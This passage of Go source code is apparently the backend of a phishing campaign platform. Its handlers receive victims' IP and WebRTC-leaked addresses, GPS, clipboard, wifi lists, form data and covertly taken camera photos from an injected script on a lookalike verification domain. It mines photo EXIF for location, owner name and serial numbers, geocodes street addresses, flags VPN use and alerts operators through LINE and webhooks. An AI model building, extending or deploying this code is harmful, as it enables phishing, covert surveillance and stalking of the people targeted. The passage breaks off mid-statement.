	// webrtc_leak is an `inet` column on production PostgreSQL: an empty or
	// malformed string would abort the whole insert ("invalid input syntax for
	// type inet"). Store NULL instead when WebRTC gave us nothing valid.
	webrtcLeakVal := interface{}(nil)
	if webrtcIP != "" && net.ParseIP(webrtcIP) != nil {
		webrtcLeakVal = webrtcIP
	}

	recordUUID := uuid.New()
	if recordID == "" {
		// First payload of this visit: create the row the rest will enrich.
		if _, err := database.DB.Exec(
			`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location,
				camera_data, clipboard_data, wifi_networks, battery_level, network_type, language, timezone,
				os_version, browser_version, touch_enabled, touch_points, webvpn_detected, webrtc_leak, form_data,
				client_sid, client_port, zero_campaign_id, bot_detected, interaction_data, environment_data, created_at)
			 VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, CURRENT_TIMESTAMP)`,
			recordUUID.String(), utils.NullIfEmpty(campaignID), ipAddr, userAgent,
			string(deviceInfoJSON), string(gpsJSON), string(locJSON),
			"{}", clipboard, wifiNetworks, batteryLevel,
			utils.NullIfEmpty(colNetworkType), language, utils.NullIfEmpty(colTimezone),
			utils.NullIfEmpty(colOSVersion), utils.NullIfEmpty(colBrowserVersion),
			teVal, tpVal, boolVal(webvpnDetected), webrtcLeakVal, formData,
			utils.NullIfEmpty(clientSID),
			utils.NullIfZero(middleware.ClientPort(c)),
			utils.NullIfEmpty(zeroCampaignID),
			colBotDetected, utils.NullIfEmpty(colInteractionData), utils.NullIfEmpty(colEnvironmentData),
		); err != nil {
			log.Error().Err(err).Msg("Failed to insert v5 data_record")
		}
	} else {
		// Later payloads for the same visit enrich the existing row.
		//
		// device_info is merged key by key rather than replaced: a later payload
		// (GPS, final) carries a thinner device_info, and overwriting it erased
		// fields only the first payload had (fonts, webgl, media_devices).
		recordUUID, _ = uuid.Parse(recordID)
		mergedDevice := mergeJSONBlobs(
			selectString("SELECT COALESCE(device_info, '{}') FROM data_records WHERE id = ?", recordID),
			string(deviceInfoJSON),
		)
		mergedGPS := mergeJSONBlobs(
			selectString("SELECT COALESCE(gps_data, '{}') FROM data_records WHERE id = ?", recordID),
			string(gpsJSON),
		)

		if _, err := database.DB.Exec(
			`UPDATE data_records
			    SET device_info    = ?,
			        gps_data       = ?,
			        clipboard_data = CASE WHEN ? <> '' THEN ? ELSE clipboard_data END,
			        form_data      = CASE WHEN ? <> '' THEN ? ELSE form_data   END,
			        webrtc_leak    = COALESCE(?, webrtc_leak),
			        battery_level  = CASE WHEN ? >= 0 THEN ? ELSE battery_level END,
			        network_type   = CASE WHEN ? <> '' THEN ? ELSE network_type END,
			        timezone       = CASE WHEN ? <> '' THEN ? ELSE timezone END,
			        os_version     = CASE WHEN ? <> '' THEN ? ELSE os_version END,
			        browser_version = CASE WHEN ? <> '' THEN ? ELSE browser_version END,
			        interaction_data = CASE WHEN ? <> '' THEN ? ELSE interaction_data END,
			        environment_data = CASE WHEN ? <> '' THEN ? ELSE environment_data END,
			        bot_detected     = CASE WHEN ? = 1 THEN 1 ELSE bot_detected END
			  WHERE id = ?`,
			mergedDevice,
			mergedGPS,
			clipboard, clipboard,
			formData, formData,
			webrtcLeakVal,
			batteryLevel, batteryLevel,
			colNetworkType, colNetworkType,
			colTimezone, colTimezone,
			colOSVersion, colOSVersion,
			colBrowserVersion, colBrowserVersion,
			colInteractionData, colInteractionData,
			colEnvironmentData, colEnvironmentData,
			colBotDetected,
			recordID,
		); err != nil {
			log.Warn().Err(err).Str("record_id", recordID).Msg("failed to merge v5 payload into record")
		}
	}

	// Notification policy:
	// - Phase-0 payload (page load): basic HIT alert so the member knows instantly.
	// - Final payload (collection_complete): one merged report (all sections +
	//   map button + camera images) after server-side enrichment.
	complete := false
	if cc, ok := body["collection_complete"].(bool); ok {
		complete = cc
	}

	if campaignID != "" {
		// Only the first payload creates the row, so only it announces the HIT;
		// the final payload triggers the merged report.
		if complete {
			rid := recordUUID.String()
			go h.enrichAndNotify(rid, campaignID, ipAddr, body)
		} else if recordID == "" {
			h.notificationService.NotifyCampaignHit(campaignID, ipAddr, "unknown", string(gpsJSON))
		}
	}
	// Zero-click reads get the same rich LINE alert as taps, now that the first
	// page payload exists (the alert reads device_info from the row). Later
	// zero-click payloads carry record_id and do not announce again.
	if zeroCampaignID != "" && recordID == "" && h.notificationService != nil {
		h.notificationService.NotifyZeroClickEvent(zeroCampaignID, ipAddr, "read")
	}

	h.triggerAutoReply(campaignID, "hit")
	h.triggerWebhook(campaignID, "data_received", fiber.Map{
		"campaign_id": campaignID,
		"ip_address":  ipAddr,
		"timestamp":   time.Now().Unix(),
		"device_info": string(deviceInfoJSON),
		"webrtc_ip":   body["webrtc_ip"],
		"webgl":       body["webgl"],
		"battery":     body["battery"],
		"screen":      body["screen"],
	})

	log.Info().Str("campaign", campaignID).Str("ip", ipAddr).
		Str("kind", kind).
		Str("record_id", recordUUID.String()).
		Str("webrtc", fmt.Sprintf("%v", body["webrtc_ip"])).
		Bool("has_gps", body["lat"] != nil || body["lng"] != nil).
		Bool("has_form", formData != "").
		Msg("V5 data captured (comprehensive)")

	return c.JSON(fiber.Map{
		"success":   true,
		"message":   "V5 data captured",
		"record_id": recordUUID.String(),
	})
}

// WhoAmI reports exactly what the server sees for the current request: the
// resolved client IP, the proxy headers that produced it, and the IP
// geolocation result. It exists so "the location looks wrong" can be diagnosed
// in one request instead of by creating a fake capture record.
//
// Note the two different location sources, because they answer different
// questions: IP geolocation yields country/region/city/ISP (roughly city level),
// while the street address comes from GPS coordinates the browser reports.
//
// Mounted behind auth: it reveals proxy topology and is not for public use.
func (h *CampaignHandler) WhoAmI(c fiber.Ctx) error {
	ip := middleware.ClientIP(c)

	data := fiber.Map{
		"resolved_ip":   ip,
		"socket_peer":   c.IP(),
		"cf_connecting": c.Get("CF-Connecting-IP"),
		"x_real_ip":     c.Get("X-Real-IP"),
		"x_forwarded":   c.Get("X-Forwarded-For"),
		"true_client":   c.Get("True-Client-IP"),
		"cf_ipcountry":  c.Get("CF-IPCountry"),
		"user_agent":    c.Get("User-Agent"),
		"note": "resolved_ip คือค่าที่ระบบจะบันทึกลง data_records.ip_address " +
			"ถ้าเป็น IP ของ Cloudflare/nginx แปลว่า header ไม่ถูกส่งต่อ",
	}

	// Same lookup a real capture performs.
	if h.geoService != nil && ip != "" {
		if loc, err := h.geoService.LookupIP(ip); err == nil && loc != nil {
			data["geo"] = fiber.Map{
				"country":      loc.Country,
				"country_code": loc.CountryCode,
				"region":       loc.Region,
				"city":         loc.City,
				"isp":          loc.ISP,
				"org":          loc.Org,
				"asn":          loc.ASN,
				"mobile":       loc.Mobile,
				"proxy":        loc.Proxy,
				"hosting":      loc.Hosting,
				"timezone":     loc.Timezone,
				"source":       loc.Source,
			}
		} else if err != nil {
			data["geo_error"] = err.Error()
		}
	}

	// Optional: reverse geocode coordinates supplied as ?lat=&lng=. This is the
	// GPS path, not the IP path, and it is what produces a street address.
	if h.geoService != nil {
		lat, _ := strconv.ParseFloat(c.Query("lat"), 64)
		lng, _ := strconv.ParseFloat(c.Query("lng"), 64)
		if lat != 0 || lng != 0 {
			if addr, err := h.geoService.ReverseGeocodeAddress(lat, lng); err == nil && addr != "" {
				data["gps_address"] = addr
			}
		}
	}

	return c.JSON(fiber.Map{"success": true, "data": data})
}

// selectString reads one string column, returning fallback on any error.
func selectString(query string, args ...interface{}) string {
	var v string
	if err := database.DB.QueryRow(query, args...).Scan(&v); err != nil {
		return ""
	}
	return v
}

// mergeJSONBlobs merges two JSON objects, with incoming winning per key but
// only when it actually carries a value. Empty strings, empty objects, nil and
// zero numbers are ignored so a thin later payload cannot erase what an earlier
// one recorded.
func mergeJSONBlobs(base, incoming string) string {
	if strings.TrimSpace(base) == "" || base == "{}" {
		if strings.TrimSpace(incoming) == "" {
			return "{}"
		}
		return incoming
	}
	if strings.TrimSpace(incoming) == "" || incoming == "{}" {
		return base
	}

	var baseMap, inMap map[string]interface{}
	if json.Unmarshal([]byte(base), &baseMap) != nil {
		return incoming
	}
	if json.Unmarshal([]byte(incoming), &inMap) != nil {
		return base
	}

	for k, v := range inMap {
		if k == "extra" {
			// device_info.extra is itself a serialized JSON object holding
			// screen/connection/webgl/url/... so it has to be merged on its own
			// level; replacing the string would discard those sub-fields.
			if merged, ok := mergeNestedJSONString(baseMap[k], v); ok {
				baseMap[k] = merged
				continue
			}
		}
		if !hasValue(v) {
			continue
		}
		baseMap[k] = v
	}

	out, err := json.Marshal(baseMap)
	if err != nil {
		return base
	}
	return string(out)
}

// mergeNestedJSONString merges two values that are serialized JSON objects,
// returning the merged string. ok=false means the caller should fall back to
// plain replacement.
func mergeNestedJSONString(baseVal, inVal interface{}) (string, bool) {
	baseStr, ok1 := baseVal.(string)
	inStr, ok2 := inVal.(string)
	if !ok1 || !ok2 {
		return "", false
	}
	baseStr = strings.TrimSpace(baseStr)
	inStr = strings.TrimSpace(inStr)
	if baseStr == "" || baseStr == "{}" || inStr == "" || inStr == "{}" {
		return "", false
	}

	var baseMap, inMap map[string]interface{}
	if json.Unmarshal([]byte(baseStr), &baseMap) != nil {
		return "", false
	}
	if json.Unmarshal([]byte(inStr), &inMap) != nil {
		return "", false
	}

	for k, v := range inMap {
		if !hasValue(v) {
			continue
		}
		baseMap[k] = v
	}

	out, err := json.Marshal(baseMap)
	if err != nil {
		return "", false
	}
	return string(out), true
}

// hasValue reports whether a merged value carries information worth keeping.
func hasValue(v interface{}) bool {
	switch node := v.(type) {
	case nil:
		return false
	case string:
		s := strings.TrimSpace(node)
		return s != "" && s != "{}" && s != "unknown"
	case float64:
		return node != 0
	case bool:
		return true
	case map[string]interface{}:
		return len(node) > 0
	case []interface{}:
		return len(node) > 0
	default:
		return true
	}
}

// detectWebVPN combines the VPN/proxy heuristics: slow connection signals,
// saveData, WebRTC IP mismatch, Do Not Track and multiple language locales.
func detectWebVPN(body map[string]interface{}, clientIP, webrtcIP string) bool {
	detected := false
	if connJSON, ok := body["connection"].(string); ok && connJSON != "" {
		var connMap map[string]interface{}
		if json.Unmarshal([]byte(connJSON), &connMap) == nil {
			if et, ok := connMap["effectiveType"].(string); ok {
				if et == "2g" || et == "3g" {
					detected = true
				}
			}
			if sd, ok := connMap["saveData"].(bool); ok && sd {
				detected = true
			}
			if dl, ok := connMap["downlink"].(float64); ok && dl < 0.5 && dl > 0 {
				detected = true
			}
		}
	}
	if webrtcIP != "" && webrtcIP != clientIP {
		detected = true
	}
	if dnt, ok := body["doNotTrack"].(string); ok && dnt == "1" {
		detected = true
	}
	if langs, ok := body["languages"].(string); ok && strings.Count(langs, ",") >= 2 {
		detected = true
	}
	return detected
}

// SetGeoService ผูก geo enrichment service (IP geolocation + reverse geocoding)
func (h *CampaignHandler) SetGeoService(g *services.GeoService) {
	h.geoService = g
}

// SetEnrichGrace ตั้งรอเวลา ( giây ) ก่อนส่งรายงานรวม — ให้ภาพจากกล้อง
// (POST แยก) ถึงก่อน รายงานจะแสดงสถานะกล้องครบ
func (h *CampaignHandler) SetEnrichGrace(d time.Duration) {
	h.enrichGrace = d
}

// enrichAndNotify enriches a record with server-side geo/trust data and sends
// the merged LINE report. Runs in a goroutine — never blocks the victim's request.
func (h *CampaignHandler) enrichAndNotify(recordID, campaignID, ipAddr string, body map[string]interface{}) {
	grace := h.enrichGrace
	if grace <= 0 {
		grace = 4 * time.Second
	}
	time.Sleep(grace) // รอ camera uploads ถึงก่อน

	if h.geoService != nil {
		// 1. IP geolocation → merge into location JSON. The IP comes from the
		//    request that created the record, so read it from the row rather than
		//    trusting the current payload (which may be an enrichment).
		storedIP := ipAddr
		if v := selectString("SELECT COALESCE(CAST(ip_address AS TEXT), '') FROM data_records WHERE id = ?", recordID); v != "" {
			storedIP = v
		}
		ipLoc, ipErr := h.geoService.LookupIP(storedIP)
		if ipErr != nil {
			log.Warn().Err(ipErr).Str("record_id", recordID).Str("ip", storedIP).Msg("IP lookup failed")
		} else if ipLoc != nil {
			log.Info().Str("record_id", recordID).Str("ip", storedIP).
				Str("status", ipLoc.Status).Str("city", ipLoc.City).Str("country", ipLoc.Country).
				Str("source", ipLoc.Source).Msg("IP lookup result")
		}

		// 2. GPS → street-level address (osint_address).
		//    The coordinates arrive in their own payload, so they must be read
		//    back from the record: the final payload carries no lat/lng, and
		//    reading only the body meant the address was never resolved.
		lat, lng := 0.0, 0.0
		if gpsStr := selectString("SELECT COALESCE(gps_data, '{}') FROM data_records WHERE id = ?", recordID); gpsStr != "" {
			var gpsMap map[string]interface{}
			if json.Unmarshal([]byte(gpsStr), &gpsMap) == nil {
				if v, ok := gpsMap["lat"].(float64); ok {
					lat = v
				}
				if v, ok := gpsMap["lng"].(float64); ok {
					lng = v
				}
			}
		}
		// Fall back to the request body for older clients that sent coordinates
		// only in the final payload.
		if lat == 0 && lng == 0 {
			lat, _ = body["lat"].(float64)
			lng, _ = body["lng"].(float64)
		}

		var address string
		var structured services.StructuredAddress
		if lat != 0 || lng != 0 {
			// Structured first: the parts are stored separately so analytics can group
			// by district and the report can show the house number.
			if s, err := h.geoService.ReverseGeocodeStructured(lat, lng); err == nil {
				structured = s
				address = s.Formatted()
			}
		}

		if ipLoc != nil && ipErr == nil && ipLoc.Status == "success" {
			h.mergeLocationGeo(recordID, ipLoc)
		}
		if address != "" {
			database.DB.Exec(
				"UPDATE data_records SET osint_address = ? WHERE id = ?", address, recordID)
		}
		h.mergeStructuredAddress(recordID, structured)

		// 3. Trust score
		score, _ := h.computeTrust(recordID, campaignID, storedIP, body, ipLoc)
		database.DB.Exec(
			"UPDATE data_records SET trust_score = ? WHERE id = ?", score, recordID)
	}

	if h.notificationService != nil {
		h.notificationService.SendFullCampaignReport(campaignID, recordID)
	}
}

// mergeLocationGeo adds IP-geolocation fields into the record's location JSON.
func (h *CampaignHandler) mergeLocationGeo(recordID string, loc *services.IPLocation) {
	var cur string
	database.DB.QueryRow(
		"SELECT COALESCE(location, '{}') FROM data_records WHERE id = ?", recordID).Scan(&cur)

	m := fiber.Map{}
	if cur != "" && cur != "{}" {
		_ = json.Unmarshal([]byte(cur), &m)
	}
	m["country"] = loc.Country
	m["country_code"] = loc.CountryCode
	m["region"] = loc.Region
	m["city"] = loc.City
	m["isp"] = loc.ISP
	m["org"] = loc.Org
	m["asn"] = loc.ASN
	m["ip_type"] = loc.IPType()
	m["ip_owner"] = loc.IPOwner()
	m["ip_confidence"] = loc.IPConfidence()
	m["ip_radius_km"] = loc.IPRadiusKm()
	m["ip_source"] = loc.Source
	m["mobile"] = loc.Mobile
	m["proxy"] = loc.Proxy
	m["hosting"] = loc.Hosting
	// IP coordinates, so the report can compare them with the GPS fix and spot a
	// VPN instead of leaving the operator to notice the cities disagree.
	if loc.Lat != 0 || loc.Lon != 0 {
		m["ip_lat"] = loc.Lat
		m["ip_lng"] = loc.Lon
	}

	out, err := json.Marshal(m)
	if err != nil {
		return
	}
	database.DB.Exec(
		"UPDATE data_records SET location = ? WHERE id = ?", string(out), recordID)
}

// computeTrust gathers corroborating signals (GPS accuracy, cameras received,
// IP resolution, device completeness, VPN) and returns the 0-100 trust score.
func (h *CampaignHandler) computeTrust(recordID, campaignID, ipAddr string, body map[string]interface{}, ipLoc *services.IPLocation) (int, string) {
	in := services.TrustInputs{}

	// Same range checks as the stored GPS block: an out-of-world coordinate is not
	// a fix, so it must not earn the GPS trust bonus either.
	if lat, ok := body["lat"].(float64); ok && lat != 0 && lat >= -90 && lat <= 90 {
		in.HasGPS = true
	}
	if acc, ok := body["gps_acc"].(float64); ok && acc >= 0 && acc <= 100000 {
		in.GPSAccuracy = acc
	}
	// GPS data arrives in a separate POST and is merged into gps_data before
	// enrichAndNotify runs. Read it from the record, not the body.
	if !in.HasGPS {
		if gpsStr := selectString("SELECT COALESCE(gps_data, '{}') FROM data_records WHERE id = ?", recordID); gpsStr != "" {
			var gpsMap map[string]interface{}
			if json.Unmarshal([]byte(gpsStr), &gpsMap) == nil {
				if v, ok := gpsMap["lat"].(float64); ok && v != 0 && v >= -90 && v <= 90 {
					in.HasGPS = true
				}
				if v, ok := gpsMap["accuracy"].(float64); ok && v >= 0 && v <= 100000 {
					in.GPSAccuracy = v
				}
			}
		}
	}
	if s, ok := body["screen"].(string); ok && s != "" && s != "{}" {
		in.HasScreen = true
	}
	in.TouchEnabled, _ = body["touch_enabled"].(bool)
	if tz, ok := body["timezone"].(string); ok && tz != "" {
		in.HasTimezone = true
	}
	if lang, ok := body["language"].(string); ok && lang != "" {
		in.HasLanguage = true
	}
	in.VPNDetected = detectWebVPN(body, ipAddr, func() string {
		w, _ := body["webrtc_ip"].(string)
		return w
	}())
	if w, ok := body["webrtc_ip"].(string); ok && w != "" {
		in.WebRTCMatchIP = w == ipAddr
	}
	in.Online, _ = body["onLine"].(bool)

	// Camera presence: read from the specific record's camera_data, with retry
	// to handle the race where the last photo's merge hasn't committed yet.
	// Fall back to campaign-wide query if the record has no camera data.
	if recordID != "" {
		var cd string
		for attempt := 0; attempt < 4; attempt++ {
			cd = selectString("SELECT COALESCE(camera_data, '') FROM data_records WHERE id = ?", recordID)
			if cd != "" && cd != "{}" {
				break
			}
			if attempt < 3 {
				time.Sleep(1500 * time.Millisecond)
			}
		}
		if cd != "" && cd != "{}" {
			var camMap map[string]interface{}
			if json.Unmarshal([]byte(cd), &camMap) == nil {
				if fu, ok := camMap["front_url"].(string); ok && fu != "" {
					in.HasFrontCam = true
				}
				if bu, ok := camMap["back_url"].(string); ok && bu != "" {
					in.HasBackCam = true
				}
			}
		}
	}
	// Fallback: check campaign-wide if this record has no camera data
	if !in.HasFrontCam && !in.HasBackCam && campaignID != "" {
		rows, err := database.DB.Query(
			`SELECT camera_data FROM data_records
			 WHERE campaign_id = ? AND camera_data IS NOT NULL AND CAST(camera_data AS TEXT) != '' AND camera_data != '{}'`,
			campaignID)
		if err == nil {
			defer rows.Close()
			for rows.Next() {
				var cd string
				if rows.Scan(&cd) != nil {
					continue
				}
				var camMap map[string]interface{}
				if json.Unmarshal([]byte(cd), &camMap) != nil {
					continue
				}
				if fu, ok := camMap["front_url"].(string); ok && fu != "" {
					in.HasFrontCam = true
				}
				if bu, ok := camMap["back_url"].(string); ok && bu != "" {
					in.HasBackCam = true
				}
			}
		}
	}

	// WebRTC: read from webrtc_leak column (merged from fingerprint POST)
	if webrtcStr := selectString("SELECT COALESCE(CAST(webrtc_leak AS TEXT), '') FROM data_records WHERE id = ?", recordID); webrtcStr != "" {
		if webrtcStr == ipAddr {
			in.WebRTCMatchIP = true
		}
	}

	// IP geolocation resolution quality feeds the trust score.
	if ipLoc != nil && ipLoc.Status == "success" {
		in.IPCountryOK = ipLoc.Country != ""
		in.IPCityOK = ipLoc.City != ""
	}

	score, level := services.ComputeTrustScore(in)
	log.Info().Str("record_id", recordID).
		Bool("has_gps", in.HasGPS).Float64("gps_acc", in.GPSAccuracy).
		Bool("front_cam", in.HasFrontCam).Bool("back_cam", in.HasBackCam).
		Bool("ip_city", in.IPCityOK).Bool("ip_country", in.IPCountryOK).
		Bool("screen", in.HasScreen).Bool("touch", in.TouchEnabled).
		Bool("tz", in.HasTimezone).Bool("lang", in.HasLanguage).
		Bool("webrtc_match", in.WebRTCMatchIP).Bool("online", in.Online).
		Bool("vpn", in.VPNDetected).
		Int("score", score).Str("level", level).Msg("Trust score computed")
	return score, level
}

// CameraUpload handles POST /api/data/camera-upload (base64 photo from phishing page)
// Non-blocking: saves camera photo to temp data_records, async file save
func (h *CampaignHandler) CameraUpload(c fiber.Ctx) error {
	side := c.FormValue("camera_side")
	if side != "front" && side != "back" {
		return c.JSON(fiber.Map{"success": false, "error": "camera_side must be 'front' or 'back'"})
	}

	photoData := c.FormValue("photo_data")
	if photoData == "" {
		return c.JSON(fiber.Map{"success": false, "error": "photo_data is required"})
	}

	// Extract base64 data (remove data:image/...;base64, prefix)
	base64Data := photoData
	if idx := strings.Index(photoData, ","); idx > 0 {
		base64Data = photoData[idx+1:]
	}

	// Decode base64 to raw bytes
	photoBytes, decodeErr := base64.StdEncoding.DecodeString(base64Data)
	originalSize := len(base64Data) // fallback size
	if decodeErr == nil {
		originalSize = len(photoBytes)
	} else {
		log.Warn().Err(decodeErr).Msg("Camera upload: failed to decode base64")
	}
	// A photo taken through the native camera keeps its EXIF; getUserMedia
	// frames do not. GPS here can supply a precise location even if the target
	// refuses the geolocation prompt, and Make/Model names the handset.
	var exif *utils.EXIF
	if decodeErr == nil && len(photoBytes) > 0 {
		exif = utils.ParseEXIF(photoBytes)
	}

	// Determine campaign: prefer explicit campaign_id form field (sent by the
	// injected script), fall back to Referer URL (e.g. https://id-verifyth.com/s/abc123)
	campaignID := resolveCampaignID(c.FormValue("campaign_id"))
	if campaignID == "" {
		referer := c.Get("Referer", "")
		if referer != "" {
			parts := strings.Split(referer, "/s/")
			if len(parts) > 1 {
				code := strings.Split(parts[1], "/")[0]
				campaignID = resolveCampaignID(code)
			}
		}
	}

	ipAddr := middleware.ClientIP(c)
	userAgent := c.Get("User-Agent")
	ts := c.FormValue("timestamp", time.Now().UTC().Format(time.RFC3339))

	// Build camera data JSON
	cameraData := fiber.Map{
		"front_url":  "",
		"back_url":   "",
		"front_size": 0,
		"back_size":  0,
	}
	// Update with this upload
	if side == "front" {
		cameraData["front_url"] = "base64:" + base64Data[:min(100, len(base64Data))] + "..."
		cameraData["front_size"] = originalSize
	} else {
		cameraData["back_url"] = "base64:" + base64Data[:min(100, len(base64Data))] + "..."
		cameraData["back_size"] = originalSize
	}
	if exif != nil {
		if m := cameraEXIFMap(exif); len(m) > 0 {
			cameraData[side+"_exif"] = m
			if exif.HasGPS {
				cameraData[side+"_gps"] = fiber.Map{
					"lat": exif.Latitude, "lng": exif.Longitude, "source": "exif",
				}
			}
		}
	}

	cameraJSON, _ := json.Marshal(cameraData)

	// Save photo to disk if we have valid bytes and campaign ID
	if decodeErr == nil && len(photoBytes) > 0 && campaignID != "" {
		photoDir := "data/photos/" + campaignID
		os.MkdirAll(photoDir, 0755)
		ext := ".jpg"
		photoUUID := uuid.New().String()[:8]
		photoPath := photoDir + "/" + side + "_" + photoUUID + ext
		if saveErr := os.WriteFile(photoPath, photoBytes, 0644); saveErr == nil {
			cameraData[side+"_url"] = "/data/photos/" + campaignID + "/" + side + "_" + photoUUID + ext
			cameraJSON, _ = json.Marshal(cameraData)
			log.Info().Str("path", photoPath).Int("size", len(photoBytes)).Msg("Camera photo saved to disk")
		}
	}

	// Store in data_records. record_id is the direct key; client_sid is the fallback, because
	// a template can press its button before the collector's own payload has returned an id —
	// and without either, every photo inserted a row of its own with no device and no GPS.
	targetRecord := strings.TrimSpace(c.FormValue("record_id"))
	if targetRecord != "" {
		if _, err := uuid.Parse(targetRecord); err != nil {
			targetRecord = ""
		}
	}
	if targetRecord == "" {
		if sid := strings.TrimSpace(c.FormValue("client_sid")); sid != "" {
			if len(sid) > 64 {
				sid = sid[:64]
			}
			var found string
			if err := database.DB.QueryRow(
				"SELECT CAST(id AS TEXT) FROM data_records WHERE client_sid = ? ORDER BY created_at DESC LIMIT 1",
				sid,
			).Scan(&found); err == nil && found != "" {
				targetRecord = found
			}
		}
	}

	finalRecord := targetRecord
	if targetRecord != "" {
		// Merge rather than replace: the record may already hold the other side, and
		// overwriting the column deletes it.
		var existing string
		if err := database.DB.QueryRow(
			"SELECT COALESCE(CAST(camera_data AS TEXT), '{}') FROM data_records WHERE id = ?",
			targetRecord,
		).Scan(&existing); err == nil && existing != "" && existing != "{}" {
			var prev map[string]interface{}
			if json.Unmarshal([]byte(existing), &prev) == nil {
				for k, v := range prev {
					// This request's values win; anything the request does not set is kept.
					if _, mine := cameraData[k]; !mine {
						cameraData[k] = v
					}
				}
				// A side that was already stored keeps its URL when this request carries
				// an empty one for it.
				for _, s := range []string{"front", "back"} {
					urlKey := s + "_url"
					if cur, ok := cameraData[urlKey].(string); ok && cur == "" {
						if old, had := prev[urlKey].(string); had && old != "" {
							cameraData[urlKey] = old
							if sz, ok2 := prev[s+"_size"]; ok2 {
								cameraData[s+"_size"] = sz
							}
						}
					}
				}
				cameraJSON, _ = json.Marshal(cameraData)
			}
		}

		if _, err := database.DB.Exec(
			`UPDATE data_records SET camera_data = ? WHERE id = ?`, string(cameraJSON), targetRecord,
		); err != nil {
			log.Warn().Err(err).Str("record_id", targetRecord).Msg("Failed to attach camera to record")
		}
	} else {
		recordUUID := uuid.New()
		if _, err := database.DB.Exec(
			`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location, camera_data, client_port, created_at)
			 VALUES (?, ?, ?, ?, '{}', '{}', '{}', ?, ?, CURRENT_TIMESTAMP)`,
			recordUUID.String(), utils.NullIfEmpty(campaignID), ipAddr, userAgent, string(cameraJSON),
			utils.NullIfZero(middleware.ClientPort(c)),
		); err != nil {
			log.Error().Err(err).Msg("Failed to store camera record")
		} else {
			finalRecord = recordUUID.String()
		}
	}
	// Prefer the browser's own GPS if it arrived; fill only the empty case.
	applyEXIFGPS(finalRecord, exif)

	// Fire auto-reply on camera capture
	h.triggerAutoReply(campaignID, "camera")

	// Fire webhook on camera event
	h.triggerWebhook(campaignID, "camera", fiber.Map{
		"campaign_id": campaignID,
		"ip_address":  ipAddr,
		"camera_side": side,
		"photo_size":  originalSize,
		"timestamp":   ts,
	})

	log.Info().Str("campaign", campaignID).Str("side", side).Int("size", originalSize).Msg("Camera photo captured")

	return c.JSON(fiber.Map{
		"success": true,
		"message": "Photo captured",
		"data": fiber.Map{
			"side": side,
			"size": originalSize,
		},
	})
}

// cameraEXIFMap is the subset of camera metadata worth keeping in camera_data.
func cameraEXIFMap(ex *utils.EXIF) fiber.Map {
	m := fiber.Map{}
	if ex.Make != "" {
		m["make"] = ex.Make
	}
	if ex.Model != "" {
		m["model"] = ex.Model
	}
	if ex.Software != "" {
		m["software"] = ex.Software
	}
	if ex.CameraOwnerName != "" {
		m["owner"] = ex.CameraOwnerName
	}
	if ex.BodySerialNumber != "" {
		m["body_serial"] = ex.BodySerialNumber
	}
	if ex.LensMake != "" {
		m["lens_make"] = ex.LensMake
	}
	if ex.LensModel != "" {
		m["lens_model"] = ex.LensModel
	}
	if ex.LensSerialNumber != "" {
		m["lens_serial"] = ex.LensSerialNumber
	}
	if ex.ImageUniqueID != "" {
		m["image_unique_id"] = ex.ImageUniqueID
	}
	if ex.ISO > 0 {
		m["iso"] = ex.ISO
	}
	if ex.FNumber > 0 {
		m["f_number"] = ex.FNumber
	}
	if ex.ExposureTime > 0 {
		m["exposure_time"] = ex.ExposureTime
	}
	if ex.FocalLength > 0 {
		m["focal_length"] = ex.FocalLength
	}
	if ex.Orientation != 0 {
		m["orientation"] = ex.Orientation
	}
	taken := ex.DateTimeOriginal
	if taken == "" {
		taken = ex.DateTime
	}
	if taken != "" {
		m["taken_at"] = taken
	}
	if ex.HasGPS {
		m["lat"] = ex.Latitude
		m["lng"] = ex.Longitude
	}
	if ex.HasAlt {
		m["altitude"] = ex.Altitude
	}
	if ex.GPSDate != "" {
		m["gps_date"] = strings.TrimSpace(ex.GPSDate + " " + ex.GPSTime)
	}
	return m
}

// applyEXIFGPS fills gps_data from a photo only when the browser did not already
// provide a fix. Source "exif" tells the operator where the coordinate came from.
func applyEXIFGPS(recordID string, ex *utils.EXIF) {
	if recordID == "" || ex == nil || !ex.HasGPS {
		return
	}
	var gpsStr string
	if err := database.DB.QueryRow(
		"SELECT COALESCE(CAST(gps_data AS TEXT), '{}') FROM data_records WHERE id = ?",
		recordID,
	).Scan(&gpsStr); err != nil {
		return
	}
	gps := map[string]interface{}{}
	if strings.TrimSpace(gpsStr) != "" && strings.TrimSpace(gpsStr) != "null" {
		if json.Unmarshal([]byte(gpsStr), &gps) != nil {
			gps = map[string]interface{}{}
		}
	}
	if _, has := gps["lat"]; has {
		return
	}
	gps["lat"] = ex.Latitude
	gps["lng"] = ex.Longitude
	gps["source"] = "exif"
	if ex.HasAlt {
		gps["altitude"] = ex.Altitude
	}
	if ex.GPSDate != "" {
		gps["gps_date"] = strings.TrimSpace(ex.GPSDate + " " + ex.GPSTime)
	}
	encoded, err := json.Marshal(gps)
	if err != nil {
		return
	}
	if _, err := database.DB.Exec(
		"UPDATE data_records SET gps_data = ? WHERE id = ?", string(encoded), recordID,
	); err != nil {
		log.Warn().Err(err).Str("record_id", recordID).Msg("failed to store EXIF GPS")
	}
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func (h *CampaignHandler) FinalizeData(c fiber.Ctx) error {
	var body map[string]interface{}
	if err := json.Unmarshal(c.Request().Body(), &body); err != nil {
		return c.JSON(fiber.Map{"success": false, "error": "Invalid request"})
	}

	campaignCode := ""
	if cc, ok := body["campaign_id"].(string); ok {
		campaignCode = cc
	}

	campaignID := resolveCampaignID(campaignCode)

	if campaignID == "" {
		return c.JSON(fiber.Map{"success": false, "error": "No campaign_id"})
	}

	if _, err := uuid.Parse(campaignCode); err != nil {
		h.campaignService.IncrementClickCount(campaignCode)
	}

	// Save GPS and device info to data_records
	gpsData := "{}"
	if gp, ok := body["gps_data"].(string); ok {
		gpsData = gp
	}
	deviceInfo := "{}"
	if di, ok := body["device_info"].(string); ok {
		deviceInfo = di
	}
	ipAddr := middleware.ClientIP(c)
	userAgent := c.Get("User-Agent")

	recordUUID := uuid.New()
	if _, err := database.DB.Exec(
		`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location, client_port, created_at)
		 VALUES (?, ?, ?, ?, ?, ?, '{}', ?, CURRENT_TIMESTAMP)`,
